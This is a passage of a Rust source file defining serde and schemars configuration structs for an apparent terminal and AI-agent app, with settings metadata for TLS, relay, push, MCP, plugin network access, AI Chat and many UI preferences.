        #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
        key_path: String,
    },
}

impl<'de> serde::Deserialize<'de> for TlsConfig {
    fn deserialize<D: serde::Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        let val = serde_json::Value::deserialize(deserializer)?;
        match val.as_object() {
            Some(obj)
                if obj.is_empty() || obj.get("mode").and_then(|v| v.as_str()) == Some("off") =>
            {
                Ok(TlsConfig::Off)
            }
            Some(obj) if obj.get("mode").and_then(|v| v.as_str()) == Some("manual") => {
                let cert_path = obj
                    .get("cert_path")
                    .and_then(|v| v.as_str())
                    .unwrap_or_default()
                    .to_string();
                let key_path = obj
                    .get("key_path")
                    .and_then(|v| v.as_str())
                    .unwrap_or_default()
                    .to_string();
                Ok(TlsConfig::Manual {
                    cert_path,
                    key_path,
                })
            }
            _ => Ok(TlsConfig::Off),
        }
    }
}

#[derive(Clone, Debug, Default, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct RelayConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) enabled: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) url: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"secret","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set_secret","clear_secret"],"confirmationClass":"execution_authority"}))]
    pub(crate) token: String,
    // `Option<bool>` (unlike the plain `bool` used by session_token_exists /
    // vapid_private_key_exists) so a partial JSON payload that OMITS this key
    // (e.g. agent MCP `config/save`, or a partial PUT /config) deserializes to
    // `None` ("caller didn't touch this") rather than defaulting to `false`
    // ("caller explicitly cleared it"). preserve_redacted_app_config_secrets
    // relies on that distinction to avoid silently deleting the stored relay
    // token — see DATA-1.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-not-setting" = "Read-only redaction presence marker, not a persisted setting."))]
    pub(crate) token_exists: Option<bool>,
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Relay-issued session identity, not a user preference."))]
    pub(crate) session_id: String,
}

#[derive(Clone, Debug, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct PushConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) enabled: bool,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"secret","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set_secret","clear_secret"],"confirmationClass":"network_exposure"}))]
    pub(crate) vapid_private_key: String,
    #[serde(default, skip_serializing_if = "is_false")]
    #[schemars(extend("x-not-setting" = "Read-only redaction presence marker, not a persisted setting."))]
    pub(crate) vapid_private_key_exists: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) vapid_public_key: String,
    #[serde(default = "default_vapid_subject")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures the owning service after persistence; a failed apply must report recovery.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) vapid_subject: String,
    /// Push service hosts the owner added beyond the built-in providers. An endpoint
    /// host matches an entry exactly or as a subdomain. HTTPS is always required.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Allows browser push subscriptions to these push service hosts; removing a host stops delivery to its subscriptions.","operations":["get","set"],"confirmationClass":"network_exposure"}))]
    pub(crate) added_providers: Vec<String>,
}

impl Default for PushConfig {
    fn default() -> Self {
        Self {
            enabled: false,
            vapid_private_key: String::new(),
            vapid_private_key_exists: false,
            vapid_public_key: String::new(),
            vapid_subject: default_vapid_subject(),
            added_providers: Vec::new(),
        }
    }
}

#[derive(Clone, Debug, Default, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct ServicesConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates server for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) server: ServerConfig,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auth for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auth: AuthConfig,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"service_restart","effect":"Reconfigures TLS protection after persistence.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) tls: TlsConfig,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates relay for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) relay: RelayConfig,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates push for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) push: PushConfig,
}

#[derive(Clone, Debug, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct ConfigRecovery {
    pub(crate) fields: Vec<String>,
    pub(crate) backup_path: String,
}

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct AppConfig {
    /// Read-only startup diagnostic, delivered through the normal config response.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-not-setting" = "Transient config recovery diagnostic, never persisted."))]
    pub(crate) config_recovery: Option<ConfigRecovery>,
    /// Old files migrate once; fresh configs and explicit saves already express intent.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Internal scrollback reflow migration marker"))]
    pub(crate) scrollback_reflow_migrated: bool,
    /// Internal one-shot legacy-default migration state; never a user setting.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Internal legacy session-duration migration marker"))]
    pub(crate) session_duration_migrated: bool,
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) shell: Option<String>,
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) font_family: String,
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates font size for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 8, max = 32))]
    pub(crate) font_size: u16,
    /// Terminal font weight (100–900, e.g. 200 = ExtraLight, 400 = Regular)
    #[serde(default = "default_font_weight")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates font weight for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 100, max = 900))]
    pub(crate) font_weight: u16,
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates theme for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("x-choice-resolver" = "themes"))]
    pub(crate) theme: String,
    /// Enable MCP HTTP API on localhost for external tool integration
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates mcp server enabled for the current owner.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) mcp_server_enabled: bool,
    /// Allow MCP agents to comment or transition Tasks items. Reads need no opt-in.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Allows MCP agents to write work items.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) mcp_work_item_writes: bool,
    /// URL patterns every `net:http` plugin may reach without an account,
    /// localhost and LAN included (#2659-b083). Same syntax as a manifest
    /// `allowedUrls` entry. Account requests keep the account host rule.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Lets every net:http plugin reach these URLs without an account, LAN included.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) plugin_http_destinations: Vec<String>,
    /// Record and show body-free outcomes of MCP tools/call requests. Default on in debug builds only.
    #[serde(default = "default_mcp_call_audit_enabled")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Starts or stops recording MCP call outcomes and showing them in Settings.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) mcp_call_audit_enabled: bool,
    /// Keep a persistent daily count of MCP calls per role and tool (no arguments or bodies). Default on.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Starts or stops the persistent daily MCP usage counts.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) mcp_usage_rollup_enabled: bool,
    /// Fixed port for MCP server (0 = OS-assigned)
    #[serde(default = "default_mcp_port")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates mcp port for the current owner.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) mcp_port: u16,
    /// Whether MCP config has been auto-installed in agent configs
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "One-time MCP installation migration marker, not a user preference."))]
    pub(crate) mcp_config_installed: bool,
    /// Preferred IDE (e.g. "vscode", "cursor")
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates ide for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("x-choice-resolver" = "installed_ides"))]
    pub(crate) ide: String,
    /// Absolute path to the one ego executable this host may launch for ACP.
    ///
    /// The only place the ACP process authority comes from. No ACP command
    /// carries it: a caller supplies a working directory and nothing else, so
    /// no connect request can choose which binary runs. It is configuration —
    /// edited in Settings and written through `save_config` like every other
    /// field here. Empty means ACP is not configured on this host and every
    /// connect is refused.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Selects the trusted executable for new ACP connections.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) ego_executable: String,
    /// Optional user-config profile passed to ego at ACP launch.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ego_profile: String,
    /// Additive instructions snapshotted when an AI Chat conversation is created.
    #[serde(default, deserialize_with = "deserialize_ai_chat_master_prompt")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Adds instructions to new AI Chat runs; existing conversations retain their launch instructions.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ai_chat_master_prompt: String,
    /// Directory every AI Chat conversation runs in. Empty means the user's home
    /// directory. Must be absolute; a missing directory is created at connect.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ai_chat_workspace: String,
    /// Shared active ego conversation for each AI Chat workspace root.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Conversation selection history; not launch configuration."))]
    pub(crate) ai_chat_sessions: HashMap<String, String>,
    /// Host-issued peer UUID for the AI Chat conversation at each root.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Host-issued durable conversation identity; never caller-editable."))]
    pub(crate) ai_chat_peer_ids: HashMap<String, String>,
    /// Launch options and durable peer identity for individually configured chats.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates ai chat launches for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ai_chat_launches: HashMap<String, crate::acp_chat::ChatLaunch>,
    /// Accepted conversational marks, indexed by conversation and native message ID.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Conversation marks; changed through the message action API."))]
    pub(crate) ai_chat_message_reactions: HashMap<String, HashMap<String, Vec<String>>>,
    /// Default font size for new terminals
    #[serde(default = "default_font_size")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 8, max = 32))]
    pub(crate) default_font_size: u16,
    /// Maximum binary attachment upload, in bytes (must be positive).
    #[serde(default = "default_attachment_max_bytes")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates attachment max bytes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 1))]
    pub(crate) attachment_max_bytes: u64,
    /// Legacy stored value; uploads now have session lifetime regardless of this value.
    #[serde(default = "default_attachment_retention_days")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates attachment retention days for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) attachment_retention_days: u32,
    /// Days closed or dead records stay in the databases (0 keeps them forever).
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Used by the next database cleanup, at startup or on the daily timer.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) retention: RetentionConfig,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates services for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) services: ServicesConfig,
    /// Show confirmation dialog when quitting with active terminals
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates confirm before quit for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) confirm_before_quit: bool,
    /// Main window close policy: ask, background (hide), or quit.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Selects whether main window close asks, hides or quits.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) close_behavior: crate::background_mode::CloseBehavior,
    #[serde(default)]
    pub(crate) background: crate::background_mode::BackgroundConfig,
    /// Show confirmation dialog when closing a terminal tab
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates confirm before closing tab for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) confirm_before_closing_tab: bool,
    /// Maximum characters for tab names before truncation
    #[serde(default = "default_max_tab_name_length")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates max tab name length for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 10, max = 60))]
    pub(crate) max_tab_name_length: u32,
    /// Split tab mode: separate (each pane gets a tab) or unified (one shared tab)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates split tab mode for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) split_tab_mode: SplitTabMode,
    /// Tab ordering mode: grouped-by-type, terminals-first, or free
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates tab ordering mode for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) tab_ordering_mode: TabOrderingMode,
    /// Cycle through all tab types (terminals + diff/md/editor) with prev/next, not just terminals
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates tab cycling all types for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) tab_cycling_all_types: bool,
    /// Show a branch's open terminals as a nested list under its sidebar row
    /// Opt-in, off by default; available whenever a branch has an open terminal.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates tab tree enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) tab_tree_enabled: bool,
    /// Draw Chat assistant text that a tool call follows in the same turn smaller and dimmer
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates chat mute intermediate text for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) chat_mute_intermediate_text: bool,
    /// Auto-show PR detail popover when a branch has PR data
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto show pr popover for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_show_pr_popover: bool,
    /// Hide draft pull requests by default; repositories may override this.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates draft PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_drafts: bool,
    /// Hide conflicting pull requests by default; repositories may override this.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates conflicting PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_conflicting: bool,
    /// Hide CI-failing pull requests by default; repositories may override this.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates CI-failing PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_ci_failing: bool,
    /// Prevent system sleep while any terminal session is busy
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates prevent sleep when busy for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) prevent_sleep_when_busy: bool,
    /// Automatically check for app updates on startup
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto update enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_update_enabled: bool,
    /// Automatically check for plugin updates on startup
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto update plugins enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_update_plugins_enabled: bool,
    /// Hold the app restart after an update install until no session is busy or awaiting input
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates defer update relaunch for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) defer_update_relaunch: bool,
    /// After an update restart, resume every agent tab whose session the agent confirmed, not only the selected branch
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates eager resume after update for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) eager_resume_after_update: bool,
    /// UI language code (e.g. "en", "it", "de")
    #[serde(default = "default_language")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates language for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) language: String,
    /// Plugin IDs that the user has disabled (not loaded on startup)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates disabled plugin ids for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) disabled_plugin_ids: Vec<String>,
    /// Local custom mods the user has disabled.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Changed through the custom mods switch"))]
    pub(crate) disabled_custom_mods: Vec<String>,
    /// Update channel: "stable", "beta" or "nightly"
    #[serde(default = "default_update_channel")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates update channel for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["stable","beta","nightly"]))]
    pub(crate) update_channel: String,
    /// Internal one-shot beta-channel migration state; never a user setting.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Internal one-time beta update-channel migration marker"))]
    pub(crate) beta_channel_migrated: bool,
    /// Agent types disabled by the user (won't appear in sidebar "Add Agent" menu)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates disabled agents for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) disabled_agents: Vec<String>,
    /// Agent types whose MCP bridge config is disabled (ensure_mcp_configs skips these)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates disabled mcp agents for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) disabled_mcp_agents: Vec<String>,
    /// MCP capability policy; the old field is accepted only for one-time migration.
    #[serde(default, alias = "disabled_native_tools")]
    pub(crate) mcp_capabilities: crate::mcp_capabilities::McpCapabilities,
    /// Host-only opt-in; legacy config enablement never grants settings authority.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "Host-issued MCP settings access policy; only trusted UI can enable it."))]
    pub(crate) settings_mcp_enabled: bool,
    /// Collapse all MCP tools into 3 meta-tools (search_tools, get_tool_schema, call_tool).
    /// Reduces AI context from ~35k to ~500 tokens. Default: false (individual tools exposed).
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates collapse tools for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) collapse_tools: bool,
    /// Show agent intent as tab title (from `intent: text (title)` tokens)
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates intent tab title for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) intent_tab_title: bool,
    /// Show suggested follow-up actions from agents (from `suggest: A | B | C` tokens)
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates suggest followups for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) suggest_followups: bool,
    /// Collect the Progress journal: the `progress` tool, its `initialize`
    /// obligation, and `intent:` capture. One flag governs all of them, which
    /// is why pause/resume of collection does not exist.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates progress tracking for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) progress_tracking: bool,
    /// Auto-copy terminal selection to clipboard
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy on select for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_on_select: bool,
    /// Honor OSC 52 clipboard-write sequences from terminal output. Disable to
    /// ignore clipboard writes emitted by displayed files/logs. Frontend-gated
    /// (the OSC 52 write executes in the renderer); stored here for persistence.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates osc52 clipboard for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) osc52_clipboard: bool,
    /// Show last prompt overlay bar at the top of the terminal
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates show last prompt for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) show_last_prompt: bool,
    /// Terminal bell style: "none", "visual", "sound", or "both"
    #[serde(default = "default_bell_style")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates bell style for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["none","visual","sound","both"]))]
    pub(crate) bell_style: String,
    /// Global OS-level hotkey combo to toggle window visibility (e.g. "CommandOrControl+Shift+T")
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates global hotkey for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) global_hotkey: Option<String>,
    /// Default issue filter mode: "assigned", "created", "mentioned", "all", or "disabled"
    #[serde(default = "default_issue_filter")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates issue filter for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["assigned","created","mentioned","all","disabled"]))]
    pub(crate) issue_filter: String,
    /// Master toggle for experimental features. Its three AI sub-flags went with
    /// the embedded engine (#784-0aec); what it still gates is the SSH Tunnels
    /// panel.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates experimental features enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) experimental_features_enabled: bool,
    /// Sub-flag: reflow scrollback history on column resize. Keeps scrollback
    /// readable when side panels temporarily narrow the terminal, without
    /// affecting cursor-addressed TUIs on the visible screen.
    ///
    /// Defaults to true, including for a config.json written before the key
    /// existed: the grid reflowed unconditionally until this flag gained a
    /// consumer, so anything else would silently change behaviour on upgrade.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates scrollback reflow for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) scrollback_reflow: bool,
    /// Terminal cursor style: "bar" (default), "block", "underline"
    #[serde(default = "default_cursor_style")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates cursor style for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["bar","block","underline"]))]
    pub(crate) cursor_style: String,
    /// Terminal renderer: "webgl" (default, GPU-accelerated) or "canvas" (CPU, no atlas bugs)
    #[serde(default = "default_terminal_renderer")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates terminal renderer for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["webgl","canvas","native"]))]
    pub(crate) terminal_renderer: String,
    /// Label each command block with its elapsed time while Ctrl+Cmd is held.
    /// Frontend-gated (the label is painted in the renderer); stored here so the
    /// choice persists — a field absent from this struct is dropped by serde on
    /// every `save_config`, which is exactly what happened to these three
    /// before they had a Settings toggle.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates show block timestamps for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) show_block_timestamps: bool,
    /// Draw command-block marks on the terminal scrollbar. Frontend-gated.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates show scrollbar marks for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) show_scrollbar_marks: bool,
    /// Let the block-fold shortcut collapse a command block's output.
    /// Frontend-gated.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates block folding enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) block_folding_enabled: bool,
    /// Content index pre-warm strategy; "disabled" suppresses background rebuilds.
    #[serde(default = "default_index_strategy")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates index strategy for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["active_and_switch","active_only","all_sequential","disabled"]))]
    pub(crate) index_strategy: String,
    /// Total heap the BM25 content indices may hold, in MB, before the least
    /// recently used are dropped (`content_index::enforce_memory_budget`).
    ///
    /// Configurable rather than a constant because the Rust backend does not
    /// hot-reload: retuning a constant would cost the user every live PTY
    /// session, while this is read from the in-memory config on every build.
    #[serde(default = "default_index_memory_budget_mb")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates index memory budget mb for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) index_memory_budget_mb: usize,
    /// Minutes of idle + unfocused before SIGSTOP on process group. 0 = disabled.
    #[serde(default = "default_standby_timeout")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates standby timeout minutes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 0, max = 60))]
    pub(crate) standby_timeout_minutes: u16,
    /// User-defined launchers shown in the "Open in" menu alongside built-ins.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates custom launchers for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}, "x-collection-key" = "id"))]
    pub(crate) custom_launchers: Vec<CustomLauncher>,
    /// Show GitLens-style inline git blame on the active line in the code editor.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates inline blame enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) inline_blame_enabled: bool,
    /// Read the github.com token from the gh CLI login when no environment token is set; on by default.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Uses the gh CLI login as a GitHub token source before OAuth.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) github_use_gh_cli: bool,
    /// Enable native PR event streams after GitHub grants preview access.
    #[serde(default)]
